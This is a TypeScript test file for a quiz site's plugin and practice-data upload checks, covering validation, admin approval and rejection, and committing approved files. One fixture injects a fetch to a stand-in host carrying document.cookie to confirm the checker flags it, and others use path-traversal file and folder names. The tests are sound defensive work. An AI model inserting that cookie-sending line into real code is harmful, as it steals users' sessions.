import { describe, it, expect, beforeAll, afterAll } from 'vitest';
import { existsSync, readFileSync, rmSync } from 'node:fs';
import { join } from 'node:path';
import { findMeta } from '@quiz/core';
import { makeTestApp, login, memberClient } from './helpers.ts';
import { vmEvaluate } from '../src/content.ts';

let t: Awaited<ReturnType<typeof makeTestApp>>;
type C = Awaited<ReturnType<typeof login>>;
let admin: C, mem: C;
beforeAll(async () => {
  t = await makeTestApp();
  admin = await login(t.app);
  mem = await memberClient(t, 'plug_up', '플러그인올린이');
}, 60000);
afterAll(() => { if (t) rmSync(t.base, { recursive: true, force: true }); });

const SUBJECT = '운영체제';
const PLUGIN = `registerPractice({
  id: 'zzplugtest', subject: '${SUBJECT}', icon: '', title: '테스트 연습', desc: '테스트',
  validate: function (it) { return typeof it.q === 'string' ? [] : ['q 가 없습니다']; },
  mount: function (root) { root.textContent = practiceItems('zzplugtest').length + '문항'; },
});
`;
const DATA = { meta: { practice: 'zzplugtest', title: '테스트 데이터' }, cats: [{ id: 'a', name: 'A' }], items: [{ cat: 'a', q: '질문1' }, { cat: 'a', q: '질문2' }] };

function form(subject: string, files: [string, string][]) {
  const fd = new FormData();
  fd.append('subject', subject);
  for (const [n, text] of files) fd.append('files', new File([text], n));
  return fd;
}

describe('플러그인 · 연습 데이터 업로드 (관리자 승인만)', () => {
  it('검사: 이름 · 과목 · 문법 · registerPractice · 위험 코드 · JSON 형식', async () => {
    const r = await mem.post('/plugin-uploads/check', form(SUBJECT, [
      ['9_테스트.js', PLUGIN],
      ['../9_나쁜이름.js', PLUGIN],
      ['bad.js', PLUGIN],
      ['10_문법.js', 'registerPractice({ id: '],
      ['11_등록없음.js', 'var x = 1;'],
      ['12_위험.js', PLUGIN.replace('mount: function (root) {', 'mount: function (root) { fetch("https://x.example/?c=" + document.cookie);')],
      ['1_데이터.json', JSON.stringify(DATA)],
      ['2_빈.json', JSON.stringify({ meta: { practice: 'zzplugtest' }, items: [] })],
      ['3_폴더.json', JSON.stringify({ meta: { practice: 'zzplugtest', folder: '../밖' }, items: [{ q: 'x' }] })],
    ]));
    expect(r.status).toBe(200);
    const [ok, trav, noNum, syn, noReg, risky, data, empty, badFolder] = r.json;
    expect(ok.ok).toBe(true);
    expect(ok.kind).toBe('plugin');
    expect(ok.targetPath).toBe(`플러그인/${SUBJECT}/9_테스트.js`);
    expect(trav.ok).toBe(true);                     // 경로는 떼고 파일 이름만 쓴다
    expect(trav.targetPath).toBe(`플러그인/${SUBJECT}/9_나쁜이름.js`);
    expect(noNum.ok).toBe(false);
    expect(syn.ok).toBe(false);
    expect(syn.messages.some((m: any) => m.where === '문법')).toBe(true);
    expect(noReg.ok).toBe(false);
    expect(risky.ok).toBe(true);
    expect(risky.messages.filter((m: any) => m.where === '관리자 확인').length).toBeGreaterThanOrEqual(2);
    expect(data.ok).toBe(true);
    expect(data.kind).toBe('practice');
    expect(data.targetPath).toBe(`${SUBJECT}/연습/zzplugtest/1_데이터.jsx`);
    expect(data.itemCount).toBe(2);
    expect(data.messages.some((m: any) => m.where === 'meta.practice')).toBe(false);   // 같은 제출 안 플러그인이 등록
    expect(empty.ok).toBe(false);
    expect(badFolder.ok).toBe(false);
  });

  it('없는 과목 · 오류 파일은 제출 안 됨', async () => {
    expect((await mem.post('/plugin-uploads/check', form('없는과목', [['9_테스트.js', PLUGIN]]))).json[0].ok).toBe(false);
    const r = await mem.post('/plugin-uploads', form(SUBJECT, [['9_테스트.js', PLUGIN], ['10_문법.js', 'registerPractice({']]));
    expect(r.status).toBe(400);
    expect((await mem.get('/plugin-uploads/mine')).json).toHaveLength(0);
  });

  it('member 는 관리자 API 를 못 쓴다 · 반려는 사유 필요 · 취소', async () => {
    const r = await mem.post('/plugin-uploads', form(SUBJECT, [['13_반려용.js', PLUGIN.replace(/zzplugtest/g, 'zzrej')]]));
    expect(r.status).toBe(200);
    const id = r.json.uploads[0].id;
    expect((await mem.get('/admin/plugin-uploads')).status).toBe(403);
    expect((await mem.post(`/admin/plugin-uploads/${id}/decide`, { approve: true })).status).toBe(403);
    expect((await admin.post(`/admin/plugin-uploads/${id}/decide`, { approve: false })).status).toBe(400);
    expect((await admin.post(`/admin/plugin-uploads/${id}/decide`, { approve: false, reason: '테스트 반려' })).json.ok).toBe(true);
    expect((await mem.get('/plugin-uploads/mine')).json[0]).toMatchObject({ status: 'rejected', rejectReason: '테스트 반려' });
    expect((await mem.del(`/plugin-uploads/${id}`)).status).toBe(409);
    const r2 = await mem.post('/plugin-uploads', form(SUBJECT, [['14_취소용.js', PLUGIN.replace(/zzplugtest/g, 'zzcan')]]));
    expect((await mem.del(`/plugin-uploads/${r2.json.uploads[0].id}`)).status).toBe(200);
  });

  it('승인 → 커밋(훅 검사) → 매니페스트에 플러그인 · 연습 데이터, 변환된 .jsx 는 데이터만', async () => {
    const r = await mem.post('/plugin-uploads', form(SUBJECT, [['9_테스트.js', PLUGIN], ['1_데이터.json', JSON.stringify(DATA)]]));
    expect(r.status).toBe(200);
    const [pid, did] = r.json.uploads.map((u: any) => u.id);
    const detail = (await admin.get(`/admin/plugin-uploads/${did}`)).json;
    expect(detail.content).toContain('zzplugtest');
    expect(detail.output).toContain('const ITEMS = ');
    for (const id of [pid, did]) {
      const d = await admin.post(`/admin/plugin-uploads/${id}/decide`, { approve: true });
      expect(d.json, JSON.stringify(d.json)).toMatchObject({ ok: true });
    }
    const m = (await mem.get('/content/manifest')).json;
    expect(m.plugins.some((p: any) => p.path === `플러그인/${SUBJECT}/9_테스트.js`)).toBe(true);
    expect(m.practiceData.some((p: any) => p.path === `${SUBJECT}/연습/zzplugtest/1_데이터.jsx`)).toBe(true);
    const jsx = readFileSync(join(t.ctx.config.contentDir, `${SUBJECT}/연습/zzplugtest/1_데이터.jsx`), 'utf8');
    expect(findMeta(jsx, vmEvaluate).practice).toBe('zzplugtest');
    expect((await mem.get(`/content/raw?path=${encodeURIComponent(`플러그인/${SUBJECT}/9_테스트.js`)}`)).json).toBe(PLUGIN);
    const mine = (await mem.get('/plugin-uploads/mine')).json.filter((u: any) => u.status === 'approved');
    expect(mine).toHaveLength(2);
    expect(mine[0].commitSha).toBeTruthy();
    // 같은 이름 다시 올리면 '교체'
    const again = (await mem.post('/plugin-uploads/check', form(SUBJECT, [['9_테스트.js', PLUGIN]]))).json[0];
    expect(again.replaces).toBe(true);
    expect(existsSync(join(t.ctx.config.contentDir, `플러그인/${SUBJECT}/9_테스트.js`))).toBe(true);
  }, 60000);
});
